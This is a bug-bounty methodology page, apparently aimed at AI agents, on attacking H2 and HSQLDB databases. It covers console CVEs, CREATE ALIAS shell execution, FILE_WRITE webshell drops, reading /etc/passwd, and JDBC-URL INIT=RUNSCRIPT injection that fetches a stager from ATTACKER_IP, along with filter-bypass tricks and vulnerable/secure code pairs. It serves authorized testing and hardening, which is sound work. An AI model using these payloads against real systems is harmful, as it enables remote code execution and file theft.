---
technology: "H2 Database"
kind: bug-bounty-methodology
audience: ai-agent
family: databases
version: 1.1 (upstream-only new unit)
last-refresh: 2026-12-02
source: "rewritten from HackTricks (src/network-services-pentesting/pentesting-web/h2-java-sql-database.md; src/network-services-pentesting/9001-pentesting-hsqldb.md), CC BY-NC 4.0, accessed 2026-11-13; enriched 2026-12-02 against primary advisories (see provenance)"
status: upstream-only
provenance: "upstream-only: zero corpus evidence by design — methodology built from the upstream reference and primary advisories, not the writeup corpus. Verified 2026-11-13: NVD/GHSA-h376-j262-vhq6 CVE-2021-42392 (H2 1.1.100–2.0.204); NVD CVE-2022-23221 (console before 2.1.210); OSV/GHSA-xm2m-2q6h-22jw CVE-2023-34468 (Apache NiFi 0.0.2–1.21.0, fixed 1.22.0); h2database.com docs (INIT/RUNSCRIPT, alias commands); hsqldb.org guide (SQL-invoked routines, management/users). Enriched 2026-12-02 (FastAPI-standard expansion): added where-the-money triage priority, VULNERABLE/SECURE pairs, noise/scope discipline, current-year CVE quick table, coverage-closeout, References. New primary-source verification 2026-12-02 via NVD JSON API: CVE-2026-41042 (Apache Gravitino <1.2.1, unauthenticated testConnection → H2 JDBC URL → INIT arbitrary Java, CVSS 9.1); CVE-2026-53751 (DataEase <2.10.24, Unicode bypass of H2 JDBC-URL validation, CVSS 8.7); CVE-2026-32939 (DataEase <2.10.20, locale case-folding blacklist bypass, CVSS 8.1 NVD); CVE-2026-59827 (Metabase, native H2 result column type OTHER → Java deserialization, CVSS 8.8 NVD, fixed 1.58.15/1.59.12/1.60.6.3/1.61.1.4); CVE-2026-59826 (Metabase, unvalidated H2 connection properties on a DB-creation path, CVSS 9.1, fixed 1.58.15.1/1.59.12/1.60.6.3/1.61.2); CVE-2026-103928 (Metabase, native-query FILE_READ/FILE_WRITE/CSVREAD/CSVWRITE/LINK_SCHEMA host file access, default sample DB is H2, CVSS 9.3, fixed 1.58.16/1.59.13/1.60.9/1.61.4); h2database.github.io functions reference (FILE_READ/FILE_WRITE/CSVWRITE/CSVREAD). Correction recorded: the prior Tool-mapping claim 'No H2-specific Metasploit module exists' is wrong — Rapid7/Metasploit ships exploit/linux/http/h2_webinterface_rce (CREATE ALIAS RCE, CVE-2018-10054 class) and exploit/linux/http/metabase_setup_token_rce (CVE-2023-38646); line corrected. Companion overview: [[h2-database|H2 Database]]."
---

# H2 Database bug bounty methodology

Target model: an H2 engine reachable as (a) a web console, (b) SQL execution inside an application, or (c) an editable JDBC URL. Every path converges on making the JVM execute Java through the SQL layer, running with the application's OS privileges. The engine has no OS sandbox — aliases run as the process.

**In scope:** the H2 engine in all its deployment shapes (embedded/in-memory, TCP server on 9092, web console on 8082) and the SQL-to-JVM bridge that makes it dangerous — `CREATE ALIAS`, `CREATE TRIGGER`, `INIT=`, `RUNSCRIPT FROM`, and the built-in file functions (`FILE_READ`/`FILE_WRITE`/`CSVREAD`/`CSVWRITE`). Also in scope: the applications that embed H2 and expose one of those surfaces through a JDBC-URL field, a native-query feature, or a connection-pool config page (Spring Boot, Apache NiFi, Metabase, DataEase, Apache Gravitino). The HSQLDB sibling (port 9001, Java Language Routines) is covered in Phase 6.

**Out of scope:** other JDBC engines (Postgres, MySQL, Oracle) except where the console is used as a generic client against them. Nothing here assumes those engines' behaviors.

**Audience:** bug bounty hunters and red teamers under written authorization. Every technique below is single-request where possible, low-volume, and evidence-oriented. Code execution inside someone else's JVM is the default payoff of this whole page — treat every alias call, every `RUNSCRIPT`, and every forced reconnect as a state-changing action that you gate, log, and clean up. Do not stage payloads on infrastructure you cannot attribute to yourself, and never fetch a `RUNSCRIPT` from a host you do not control.

## Where the money is (triage priority)

Work the surfaces in payoff-weighted order. The 2026 advisory cluster (Gravitino, DataEase, Metabase) confirms the live technique: the application around H2 is the exploit vehicle, and the control that keeps failing is **JDBC-URL / native-query validation**. Hunt that before you hunt the console.

| Priority | Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|---|
| 1 | App-mediated JDBC-URL injection (pool config, connection-details API, `testConnection`) | URL saved and a NEW connection forced | sometimes (Gravitino CVE-2026-41042 is unauthenticated) | `INIT=RUNSCRIPT` RCE — Critical |
| 2 | App SQL execution on an H2 backend (SQLi, native-query feature) | stacked/multi-statement or a native-SQL console | often | SQL → alias/deserialization RCE — Critical |
| 3 | H2 Console login (8082 conventional) | console reachable off-localhost | version-gated: CVE-2021-42392 (≤2.0.204) / CVE-2022-23221 (<2.1.210) | RCE — Critical |
| 4 | Console login, fresh-DB creds | `sa`/empty accepted (embedded create-on-connect; remote creation off by default on current versions) | no (needs the DB to accept creation) | SQL → alias RCE — Critical |
| 5 | Native-query file primitives (`FILE_READ`/`FILE_WRITE`/`CSVWRITE`/`LINK_SCHEMA`) | authed native-SQL feature on an H2 datasource (Metabase CVE-2026-103928) | no | host file read/write — High/Critical |
| 6 | HSQLDB server (9001) | server actually bound remotely (rare; usually localhost/in-memory) | no (`sa`/blank check) | JRT gadget RCE — High |

Phases 1–2 build your target map; Phases 3–5 are where the payouts are; Phase 6 rounds out the HSQLDB sibling. Work them in order on a fresh target.

## Triage table

| Surface | Gate | Pre-auth? | Payoff |
|---|---|---|---|
| H2 Console login (8082 conventional) | console reachable | version-gated: CVE-2021-42392 (≤2.0.204) / CVE-2022-23221 (<2.1.210) | RCE — Critical |
| Console login, fresh-DB creds | `sa`/empty accepted (embedded create-on-connect; remote creation disabled by default on current versions) | no (needs the DB to accept creation) | SQL → alias RCE — Critical |
| App SQL injection on H2 backend | stacked queries / multi-statement context | often | SQL → alias RCE — Critical |
| Editable JDBC URL (pool config, connection-details API) | URL saved and a NEW connection forced | no (authed config surface) | `INIT=RUNSCRIPT` RCE — Critical |
| CVE-2023-34468 surface (NiFi DBCPConnectionPool / HikariCPConnectionPool) | NiFi 0.0.2–1.21.0, authorized flow config | no | H2 URL code injection — High/Critical |
| HSQLDB server (9001) | server actually bound remotely (rare; usually localhost/in-memory) | no (`sa`/blank check) | JRT gadget RCE — High |

## Phase 1 — fingerprint

Goal: confirm you are talking to H2 (or an app backed by it), recover the deployment mode and version, and capture the baseline you will diff against.

- Console: login form with a JDBC URL field, driver class, user, password. URL shapes identify the mode: `jdbc:h2:mem:NAME` (in-memory), `jdbc:h2:file:/path` (embedded file), `jdbc:h2:tcp://HOST/NAME` (server), `jdbc:h2:ssl://...` (TLS).
- In apps: `org.h2.Driver` in configs/stack traces, `jdbc:h2:` in properties/YAML, `SELECT H2VERSION()` if you have SQL.
- HSQLDB: nmap shows the service as a JDBC listener (`9001/tcp open jdbc`); the connection URL shape is `jdbc:hsqldb:hsql://TARGET_HOST/DBNAME` — the database name is required, recover it from app configs after compromising the box (`grep -rP 'jdbc:hsqldb.*password.*' /path/to/search`).
- Version is destiny: ≤2.0.204 → unauthenticated console CVE-2021-42392 candidate; <2.1.210 → CVE-2022-23221 candidate; 2.x current → console remote DB creation off by default, hunt creds/URL-injection instead.

Commands and expected output:

```bash
# Is the conventional console port up, and does it answer with the H2 login UI?
nmap -p 8082,9092,9001 -sV example.com
# -> 8082/tcp open  http    H2 database http console   (or an app's own banner)

# The console landing page names itself in the HTML <title> and asset paths
curl -s http://example.com:8082/ | grep -iE 'h2 console|login.jsp|<title>'
# -> <title>H2 Console</title>   and references to /login.do, /query.do

# Off-localhost console that refuses you is still a positive fingerprint:
curl -s http://example.com:8082/
# -> "Sorry, remote connections ('webAllowOthers') are disabled on this server."
#    = H2 console present, bound local-only (default) — note it and move on
```

Inside an app with SQL reach, the version function is the single cleanest tell:

```sql
SELECT H2VERSION();        -- -> e.g. 2.2.224   (destiny: see the version gate above)
CALL DATABASE_PATH();      -- in-memory returns NULL; a file path reveals embedded mode
```

- Evidence to capture: the verbatim console `<title>`/banner (or the `webAllowOthers` refusal), the `H2VERSION()` string, the JDBC URL shape, and whether the console reached you off-localhost or only on 127.0.0.1. The version string decides Phase 3 eligibility; record it before you touch anything else.
- Decision point: a reachable console on an old version (≤2.0.204 / <2.1.210) routes you straight to Phase 3. A current 2.x console routes you to Phase 2 (creds) and Phase 5 (URL injection). An H2 you only see as `org.h2.Driver` in a stack trace routes you to the application surface — Phase 5 first.

## Phase 2 — access

Goal: get a SQL channel, by credentials or by creating a fresh database you own.

1. Try `sa` with an empty password, then `sa`/`sa` — a fresh embedded database makes the supplied user its admin, and `sa` is the habitual choice. Failure is expected on configured apps; keep going via the URL/SQLi doors.
2. Known creds for another engine? The console connects to *any* JDBC URL you give it with the supplied driver/creds — use it as a generic SQL client once you hold credentials.
3. Embedded create-on-connect: pointing an embedded URL at a nonexistent DB creates it with your supplied user as administrator. Current versions block this remotely through the console/server unless explicitly enabled — on old 1.x installs it often just works.

```bash
# Console login is a form POST — sa + empty password against a fresh in-memory DB
curl -s -i http://example.com:8082/login.do \
  --data-urlencode 'driver=org.h2.Driver' \
  --data-urlencode 'url=jdbc:h2:mem:testdb' \
  --data-urlencode 'user=sa' \
  --data-urlencode 'password='
# -> 200 with a session + the query UI = you own an admin SQL channel
# -> an error page ("Wrong user name or password", or a creation-disabled message) = move on
```

- Expected secure behavior on a current, configured target: remote creation refused, `sa`/empty rejected, the console bound to localhost. That is not a finding by itself — it is the signal to pivot to Phase 5 (the JDBC-URL surface an *application* exposes) rather than the raw console.
- Evidence to capture: the exact credential pair that worked (or the refusal text), and whether the DB you reached was pre-existing (app data) or one you created (`jdbc:h2:mem:...`). Creating your own in-memory DB to run alias payloads is clean and reversible; touching the application's real database is not — prefer the former for PoC.
- Noise discipline: `sa`/empty plus one or two obvious pairs is a configuration check, not a credential-stuffing campaign. Do not point a wordlist at the console login.

## Phase 3 — CVE gates (console, unauthenticated)

Preconditions: a console you can reach off-localhost (Phase 1 confirmed it answered you, not the `webAllowOthers` refusal) running a version inside the gate. These are the two genuinely pre-auth console RCEs; both are >1 year old, so they are version checks, not the main event — a current 2.x console closes both.

| CVE | Versions | Mechanism | Notes |
|---|---|---|---|
| CVE-2021-42392 | 1.1.100 – 2.0.204 | `org.h2.util.JdbcUtils.getConnection` takes a driver class name + URL; a JNDI driver name and LDAP/RMI URL → code loading. Reachable through the console **without authentication** (GHSA-h376-j262-vhq6 / JFrog). Fixed in 2.0.206 (2022-01-05), which restricts JNDI URLs to the local `java` protocol. CWE-502. | Post-2020 JDKs restrict remote JNDI codebase loading — on hardened runtimes the classic LDAP vector degrades to a local-class gadget problem. Confirm the target JDK before promising RCE. |
| CVE-2022-23221 | console before 2.1.210 | `jdbc:h2:mem` URL containing `IGNORE_UNKNOWN_SETTINGS=TRUE;FORBID_CREATION=FALSE;INIT=RUNSCRIPT` → script runs at connect (NVD: explicitly a different bug than CVE-2021-42392). Fixed in 2.1.210. | Self-contained if your `RUNSCRIPT FROM` URL is fetchable by the target — no outbound-JNDI dependency. |

```sql
-- CVE-2022-23221 shape: the whole payload rides in the JDBC URL the console connects with
-- url = jdbc:h2:mem:x;IGNORE_UNKNOWN_SETTINGS=TRUE;FORBID_CREATION=FALSE;INIT=RUNSCRIPT FROM 'http://ATTACKER_IP/poc.sql'
-- poc.sql then carries the CREATE ALIAS payload from Phase 4
```

- Decision point: version ≤2.0.204 → try CVE-2021-42392 first, but **check the target JDK's JNDI posture** before you promise RCE (a modern JDK neuters the remote-codebase LDAP vector). Then CVE-2022-23221, which does not depend on outbound JNDI — only on the target being able to fetch your `RUNSCRIPT` URL.
- Evidence to capture: the version string from Phase 1, the single request that triggered execution, and your HTTP access log showing the target fetched `poc.sql` (for the RUNSCRIPT vector) or your LDAP/RMI listener log (for the JNDI vector). One request, one log line — that is the PoC.
- Trap note: **CVE-2021-42342 is not H2** — it is a GoAhead CGI-prefix issue; any reference tying that number to the H2 console is a miscite.

## Phase 4 — SQL execution → OS command (alias)

Preconditions: any SQL channel with rights to `CREATE ALIAS` (fresh DB admin, `sa`, or injection into a context that reaches DDL). The engine compiles the Java source in-process via `javax.tools`, then runs it when you call the alias — SQL execution equals JVM code execution unless hardening removed the feature.

With SQL rights, bind a Java function and call it. Write your own body — this variant wraps the command in a shell so pipes/redirects work (`Runtime.exec` does not parse metacharacters itself):

```sql
CREATE ALIAS EXEC AS $$ String exec(String c) throws Exception {
  return new java.util.Scanner(Runtime.getRuntime()
      .exec(new String[]{"/bin/sh","-c",c}).getInputStream())
      .useDelimiter("\\A").next(); } $$;
CALL EXEC('id');
-- Windows targets: {"cmd","/c",c}
```

- On 1.x engines a `CREATE TRIGGER ... AS $$//javascript ... $$` body (Nashorn) is an equivalent primitive — the Metabase 2023 pre-auth chain (CVE-2023-38646, Assetnote research) used exactly that: an injected connection string carried a `CREATE TRIGGER ... $$//javascript ... new java.net.URL('http://...')...$$` payload. 2.x dropped the JavaScript source form.
- If aliases/triggers are stripped by hardening, `RUNSCRIPT FROM` (below) still executes arbitrary SQL files — file-read/write primitives in SQL are the fallback hunt.

### File primitives (no alias needed)

H2 ships built-in functions that read and write the host filesystem from plain SQL — these survive on targets where `CREATE ALIAS` is unavailable, and they are exactly what Metabase's **CVE-2026-103928** exposed to native-query users (the default Metabase sample database is H2). They run as the JVM's OS user:

```sql
-- Read a host file into the result set (FILE_READ returns a BLOB/CLOB)
SELECT CONVERT(FILE_READ('/etc/passwd', NULL) AS VARCHAR);

-- Write a host file (webshell drop into a servlet root, config overwrite, etc.)
CALL FILE_WRITE(CAST('<%= "pwned" %>' AS BLOB), '/srv/app/webroot/x.jsp');

-- CSVWRITE exports a query result to an arbitrary path; CSVREAD is a table function that reads one
CALL CSVWRITE('/srv/app/webroot/x.jsp', 'SELECT ''<%= "pwned" %>'' AS data');
SELECT * FROM CSVREAD('/etc/passwd');
```

- Evidence to capture: for `FILE_READ`, a short non-sensitive marker file you placed yourself, or the first line of a benign host file — never exfiltrate more than the proof needs. For `FILE_WRITE`/`CSVWRITE`, write a uniquely named, inert marker file and read it back, then delete it. Do not overwrite application files to prove the point.

### Code pairs — the alias/URL sink

```java
// VULNERABLE — an application hands an untrusted user a native-SQL console on its H2 datasource
//   with no restriction on DDL. CREATE ALIAS compiles Java; the file functions reach the disk.
//   (The Metabase 2026 cluster is this failure at scale: native queries against an H2 connection.)
statement.execute(userSuppliedSql);   // user sends CREATE ALIAS ... $$ Runtime.exec ... $$

// SECURE — do not expose H2 as a user-queryable datasource at all; if a reporting feature must
//   run user SQL, back it with an engine that has no SQL-to-JVM bridge and no file functions,
//   run it read-only on a least-privilege account, and reject multi-statement / DDL input.
```

## Phase 5 — JDBC URL / connection-pool injection

Preconditions: an application feature that lets you set or edit an H2 JDBC URL and then forces a new connection — a connection-pool config page, a connection-details API, or a `testConnection`-style validator. This is **priority 1** on current targets: the 2026 advisories (Gravitino, DataEase, Metabase) are all this bug.

When an application lets you edit an H2 JDBC URL, treat the field as code execution:

1. Set the URL to `jdbc:h2:mem:maint;INIT=RUNSCRIPT FROM 'http://ATTACKER_IP/poc.sql'`.
2. Force a **new** connection: disable/re-enable the pool, restart the dependent job, or otherwise trigger reconnect — pooled connections never re-read the URL.
3. Serve `poc.sql` from a simple HTTP server; the access log confirms the trigger. Pause scheduled tasks while iterating — some apps reconnect on a schedule and will fetch the script repeatedly.
4. Stage 2 in the script: the `CREATE ALIAS` payload above, or anything else SQL can reach.

```bash
# Stage the second-stage SQL, then watch for the single fetch that proves the trigger
printf "CREATE ALIAS X AS \$\$ void x() throws Exception { Runtime.getRuntime().exec(new String[]{\"/bin/sh\",\"-c\",\"id > /tmp/h2poc\"}); } \$\$;\nCALL X();\n" > poc.sql
python3 -m http.server 80
# -> access.log shows ONE GET /poc.sql from the target the moment the pool reconnects = PoC
```

Version gate for the flagship 2023 instance: **CVE-2023-34468** — Apache NiFi 0.0.2–1.21.0 let an authorized user configure a Database URL with the H2 driver for code execution in `DBCPConnectionPool`/`HikariCPConnectionPool`; 1.22.0 validates the URL and rejects H2 JDBC locations. NiFi pre-check: if your user can already create/schedule processors like `ExecuteProcess`, that flow-admin level is OS command execution without any H2 detour — report the simpler finding.

### Current-year instances of this exact bug (2026)

- **Apache Gravitino — CVE-2026-41042 (CVSS 9.1, pre-auth).** Unauthenticated callers supply a malicious H2 JDBC URL to the `testConnection` API; H2's `INIT` parameter runs arbitrary Java on the server. Affected <1.2.1, fixed 1.2.1. This is the cleanest pre-auth instance of the whole phase — no pool, no reconnect, the validator itself opens the connection.
- **Metabase — CVE-2026-59826 (CVSS 9.1, authed admin).** A database-creation code path did not validate unsafe H2 connection properties, so an authenticated administrator could register a crafted H2 connection and execute Java. Affected ≥1.55.0, fixed 1.58.15.1 / 1.59.12 / 1.60.6.3 / 1.61.2.
- **Metabase — CVE-2026-59827 (CVSS 8.8 NVD, authed native-query user).** A different vector in the same product: a native H2 query returning a result column of type `OTHER` deserializes arbitrary Java objects without validation → RCE. Affected ≥1.58.0, fixed 1.58.15 / 1.59.12 / 1.60.6.3 / 1.61.1.4. Worth knowing because it does not need a JDBC-URL field — just the ability to run native SQL and shape a result column.

### The validation-bypass pattern (why these keep shipping)

Applications that cannot forbid H2 outright try to **blacklist** the dangerous settings in the URL string. Two 2026 DataEase CVEs show the blacklist losing, and both generalize to any app you find doing substring/case checks on a JDBC URL:

- **CVE-2026-32939 (CVSS 8.1 NVD, fixed 2.10.20).** The validator folds case with the server's *default* locale while H2 normalizes settings with `Locale.ENGLISH`. Under a Turkish locale, `toUpperCase()` maps `i` → `İ`, so `iNIT=` does not match an `INIT` blacklist but H2 still honors it.
- **CVE-2026-53751 (CVSS 8.7, fixed 2.10.24).** Special Unicode characters in the setting name bypass the validation logic entirely, smuggling `init`/`runscript` past the filter.

```java
// VULNERABLE — substring/case blacklist on a user-supplied H2 JDBC URL
String u = userSuppliedUrl;
if (u.toUpperCase().contains("INIT") || u.toUpperCase().contains("RUNSCRIPT"))
    throw new IllegalArgumentException("blocked");
DriverManager.getConnection(u);
// bypass A (CVE-2026-32939): toUpperCase() uses the JVM default locale; under tr-TR,
//   'iNIT' does not fold to 'INIT' but H2 parses it with Locale.ENGLISH and runs it
// bypass B (CVE-2026-53751): a Unicode variant of the setting name never matches .contains()

// SECURE — do not blacklist settings; allowlist the whole URL. Forbid jdbc:h2 for any
//   user-defined datasource, or parse the settings deterministically with Locale.ROOT and
//   reject the connection if INIT / RUNSCRIPT / IGNORE_UNKNOWN_SETTINGS / FORBID_CREATION
//   appear at all — fail closed, never fold-then-match.
```

- Decision point: a JDBC-URL field that round-trips your value and forces a reconnect → `INIT=RUNSCRIPT` + forced reconnect; watch for connection-recycle schedules that re-trigger. A field that *rejects* obvious `INIT=`/`RUNSCRIPT` → try the case/locale and Unicode bypasses above before concluding it is safe.
- Evidence to capture: the stored URL (redact app secrets), the single access-log line for `poc.sql` (or the `testConnection` response for Gravitino-style validators), and the command output your second stage left behind in an inert marker file. Pause any reconnect schedule before you iterate so you do not hammer your own stager.

## Phase 6 — HSQLDB routines (section)

Preconditions: an HSQLDB server actually bound to the network (9001) — rare; usually in-memory or localhost-only, so reaching it on the wire typically means you already have a foothold and are escalating. Recover the database name and real credentials from app configs first.

Enumeration/entry: download HSQLDB, extract `hsqldb/lib/hsqldb.jar`, and launch the bundled Swing manager (`java -jar hsqldb.jar`) to connect with recovered credentials at `jdbc:hsqldb:hsql://TARGET_HOST/DBNAME`.

JRT rules: functions (return value) are invoked with `VALUES`, void methods are procedures invoked with `CALL`; an `hsqldb.method_class_names` allowlist may restrict callable classes.

Read a Java system property (recon inside the engine's JVM):

```sql
CREATE FUNCTION getprop(IN key VARCHAR) RETURNS VARCHAR LANGUAGE JAVA
DETERMINISTIC NO SQL
EXTERNAL NAME 'CLASSPATH:java.lang.System.getProperty';
VALUES(getprop('user.name'));
```

Write a file (webshell drop) on older JDKs where the internal class is visible and allowed — `com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename` writes hex-decoded bytes; this is JDK- and module-policy-dependent and fails on modern runtimes. The 1024-byte cap below is the declared `VARBINARY(1024)` parameter, adjustable — not a gadget limit:

```sql
CREATE PROCEDURE writetofile(IN paramString VARCHAR, IN paramArrayOfByte VARBINARY(1024))
LANGUAGE JAVA DETERMINISTIC NO SQL EXTERNAL NAME
'CLASSPATH:com.sun.org.apache.xml.internal.security.utils.JavaUtils.writeBytesToFilename';
CALL writetofile('/path/ROOT/shell.jsp', CAST('3c25402070616765...' AS VARBINARY(1024)));
```

- Evidence to capture: the `getprop('user.name')` return (proves JVM-context code execution harmlessly), and the `method_class_names` allowlist state if you can read it — a restrictive allowlist that blocks the file-write gadget is itself worth documenting as the control that held.
- Decision point: found HSQLDB 9001 remotely → you likely already have a foothold; pivot to credential grep + JRT gadgets rather than treating it as an internet-facing finding.

## Decision points

- Console reachable, version ≤2.0.204 → CVE-2021-42392 first (check target JDK JNDI posture), then CVE-2022-23221.
- Any SQL execution → alias payload; verify command output channel before escalating (DNS/HTTP callback beats console output).
- Config page with a JDBC URL → `INIT=RUNSCRIPT` + forced reconnect; watch for connection-recycle schedules that re-trigger. Rejected obvious settings → try the locale/Unicode blacklist bypasses (Phase 5).
- Native-SQL feature on an H2 datasource but no URL field → file primitives (`FILE_READ`/`FILE_WRITE`/`CSVWRITE`) and the `OTHER`-column deserialization vector (Metabase CVE-2026-59827 class).
- Found HSQLDB 9001 remotely → you likely already have a foothold; pivot to credential grep + JRT gadgets.

## Noise and scope discipline

What NOT to do at volume, and what to gate:

- **No credential floods against the console.** `sa`/empty plus one or two habitual pairs is a config check; a wordlist is not. H2 consoles are often unowned surfaces — do not turn a quiet finding into an alertable one.
- **Every `RUNSCRIPT` fetch is attacker-controlled outbound.** Stage `poc.sql` only on infrastructure you can attribute to yourself and the engagement; never fetch from a third party. Pause the app's reconnect schedule while iterating so you trigger one fetch per test, not a loop.
- **State-changing actions are explicitly gated.** `CREATE ALIAS` + `CALL`, `FILE_WRITE`/`CSVWRITE`, any `RUNSCRIPT` — each one executes code or touches disk. Prefer a throwaway `jdbc:h2:mem:...` database you create for PoC over the application's real database. Write inert, uniquely named marker files, read them back, and delete them.
- **Do not exfiltrate.** `FILE_READ` on a benign host file's first line, or a marker you placed, proves the primitive. Reading secrets you do not need is out of scope and out of proportion.
- **Clean up.** Drop the aliases/functions/procedures you created, delete marker files, and close the throwaway database. Record what you created so the report's cleanup section is complete.

## Verified CVE quick table (weighted to current-year)

All version/score data verified 2026-12-02 against NVD (JSON API) and GHSA; pre-2025 rows are one-line context per the techniques-over-archaeology rule. The 2026 cluster is the live technique — app-mediated JDBC-URL / native-query injection into H2.

| Product | CVE | Mechanism | Pre-auth? | Fixed / score |
|---|---|---|---|---|
| Apache Gravitino | CVE-2026-41042 | `testConnection` API accepts a malicious H2 JDBC URL → `INIT` runs arbitrary Java | **yes** | <1.2.1 → 1.2.1 (CVSS 9.1) |
| Metabase | CVE-2026-103928 | native-query users call `FILE_READ`/`FILE_WRITE`/`CSVREAD`/`CSVWRITE`/`LINK_SCHEMA`; default sample DB is H2 | authed native-query | →1.58.16/1.59.13/1.60.9/1.61.4 (CVSS 9.3) |
| Metabase | CVE-2026-59826 | DB-creation path does not validate unsafe H2 connection properties → Java exec | authed admin | →1.58.15.1/1.59.12/1.60.6.3/1.61.2 (CVSS 9.1) |
| Metabase | CVE-2026-59827 | native H2 result column type `OTHER` → deserialization of arbitrary Java objects | authed native-query | →1.58.15/1.59.12/1.60.6.3/1.61.1.4 (CVSS 8.8 NVD) |
| DataEase | CVE-2026-53751 | special Unicode chars bypass H2 JDBC-URL validation → smuggle `init`/`runscript` | authed config | <2.10.24 → 2.10.24 (CVSS 8.7) |
| DataEase | CVE-2026-32939 | locale case-folding mismatch (`toUpperCase()` vs H2 `Locale.ENGLISH`) bypasses blacklist | authed config | <2.10.20 → 2.10.20 (CVSS 8.1 NVD) |
| Apache NiFi | CVE-2023-34468 | `DBCPConnectionPool`/`HikariCPConnectionPool` accept an H2 URL → code injection | authed flow admin | 0.0.2–1.21.0 → 1.22.0 |
| Metabase | CVE-2023-38646 | pre-auth setup-token → H2 connection-string carrying a `//javascript` trigger → RCE | **pre-auth** | →0.46.6.1 |
| H2 console | CVE-2022-23221 | `jdbc:h2:mem` URL with `IGNORE_UNKNOWN_SETTINGS;FORBID_CREATION=FALSE;INIT=RUNSCRIPT` | **pre-auth** (console <2.1.210) | →2.1.210 |
| H2 console | CVE-2021-42392 | `JdbcUtils.getConnection` JNDI driver-class + LDAP/RMI URL | **pre-auth** (console 1.1.100–2.0.204) | →2.0.206 |
| H2 console | CVE-2018-10054 | `CREATE ALIAS` RCE via the web console (remotely only with non-default `webAllowOthers=true`) | context line | vendor: "not designed to run outside a secure environment" |

Trap checked: **CVE-2021-42342 is a GoAhead CGI issue, not H2.** A FastAPI-style "critical H2-core RCE" claim with no advisory link is extraordinary — demand the GHSA/NVD record before you report it.

## Coverage closeout — falsifiable claims

Frame coverage as claims you actively tried to *disprove*. A claim you attacked hard and could not break is evidence; a ticked checklist is not. For each, record the method, the payloads, the result, and the boundary you did not cross.

| Claim you tried to prove | Rejected (secure) if |
|---|---|
| An unauthenticated caller reaches a SQL/URL channel | the console refuses off-localhost (`webAllowOthers` disabled) AND no app surface accepts an H2 JDBC URL / native SQL pre-auth |
| The console version is in a pre-auth RCE gate | `H2VERSION()` ≥ 2.1.210 (closes CVE-2021-42392 and CVE-2022-23221) |
| A stored JDBC URL reaches `INIT=RUNSCRIPT` | the app forbids `jdbc:h2` for user datasources, or allowlists the URL — and the locale/Unicode blacklist bypasses (Phase 5) also fail |
| SQL reach becomes JVM code execution | `CREATE ALIAS`, the `//javascript` trigger, the `OTHER`-column deserialization vector, AND the file functions are all unavailable or refused |
| A native-SQL feature reaches the host filesystem | `FILE_READ`/`FILE_WRITE`/`CSVWRITE`/`LINK_SCHEMA` are blocked or the datasource is not H2 |
| HSQLDB on 9001 is an internet-facing finding | the service is bound to localhost / in-memory, reachable only post-foothold |

The one claim you can rarely close from outside: whether an embedded H2 jar inside a packaged app is patched. Container images and lockfiles can pin a stale 1.4.x jar long after the app looks current — name "audit the deployed jar, not the repo" as a requirement on the customer, not a property you verified from the wire.

## Tool mapping (named in prose)

nmap for port/service discovery on 8082/9092/9001; curl for console form interaction; Python `http.server` to stage `RUNSCRIPT` payloads; the H2 jar itself (`java -cp h2.jar org.h2.tools.Shell`) as a command-line client when you hold TCP-server creds; the HSQLDB jar's `DatabaseManagerSwing` GUI for HSQLDB. Metasploit does ship H2-relevant modules — `exploit/linux/http/h2_webinterface_rce` automates the `CREATE ALIAS` web-console RCE (the CVE-2018-10054 class, which needs `webAllowOthers=true`), and `exploit/linux/http/metabase_setup_token_rce` automates the Metabase CVE-2023-38646 chain — but the application around the database is still the usual exploit vehicle for everything in Phase 5.

## References

- NVD, CVE-2021-42392 (H2 console JdbcUtils.getConnection JNDI RCE) — https://nvd.nist.gov/vuln/detail/CVE-2021-42392
- JFrog, "The JNDI Strikes Back — Unauthenticated RCE in H2 Database Console" — https://jfrog.com/blog/the-jndi-strikes-back-unauthenticated-rce-in-h2-database-console/
- CERT-EU Security Advisory 2022-002 (CVE-2021-42392, versions 1.1.100–2.0.204, fixed 2.0.206) — https://cert.europa.eu/publications/security-advisories/2022-002/
- NVD, CVE-2022-23221 (H2 Console <2.1.210, INIT=RUNSCRIPT URL) — https://nvd.nist.gov/vuln/detail/CVE-2022-23221
- Red Hat Bugzilla 2044596 (CVE-2022-23221, remote class loading via JNDI) — https://bugzilla.redhat.com/show_bug.cgi?id=2044596
- NVD JSON, CVE-2026-41042 (Apache Gravitino <1.2.1, testConnection H2 JDBC URL → INIT) — https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-41042
- NVD JSON, CVE-2026-53751 (DataEase <2.10.24, Unicode H2 JDBC-URL validation bypass) — https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-53751
- NVD JSON, CVE-2026-32939 (DataEase <2.10.20, locale case-folding blacklist bypass) — https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-32939
- NVD JSON, CVE-2026-59827 (Metabase, H2 OTHER-column deserialization) — https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-59827
- NVD JSON, CVE-2026-59826 (Metabase, unvalidated H2 connection properties on DB-creation path) — https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-59826
- NVD JSON, CVE-2026-103928 (Metabase, native-query FILE_READ/FILE_WRITE/CSVREAD/CSVWRITE/LINK_SCHEMA) — https://services.nvd.nist.gov/rest/json/cves/2.0?cveId=CVE-2026-103928
- OSV/GHSA-xm2m-2q6h-22jw, CVE-2023-34468 (Apache NiFi 0.0.2–1.21.0, H2 URL code injection, fixed 1.22.0) — https://osv.dev/vulnerability/GHSA-xm2m-2q6h-22jw
- Assetnote, "Chaining our way to Pre-Auth RCE in Metabase (CVE-2023-38646)" — https://blog.assetnote.io/2023/07/22/pre-auth-rce-metabase/
- NVD, CVE-2018-10054 (H2 CREATE ALIAS RCE; vendor: not for untrusted environments) — https://nvd.nist.gov/vuln/detail/CVE-2018-10054
- Snyk, SNYK-JAVA-COMH2DATABASE-31685 (CVE-2018-10054 remotely exploitable only with webAllowOthers=true) — https://security.snyk.io/vuln/SNYK-JAVA-COMH2DATABASE-31685
- Rapid7, Metasploit module exploit/linux/http/h2_webinterface_rce — https://www.rapid7.com/db/vulnerabilities/exploit/linux/http/h2_webinterface_rce
- Rapid7, Metasploit module exploit/linux/http/metabase_setup_token_rce — https://www.rapid7.com/db/modules/exploit/linux/http/metabase_setup_token_rce/
- H2 Database functions reference (FILE_READ, FILE_WRITE, CSVWRITE, CSVREAD) — https://h2database.github.io/html/functions.html
- H2 Database advanced docs (console, webAllowOthers) — https://h2database.com/html/advanced.html
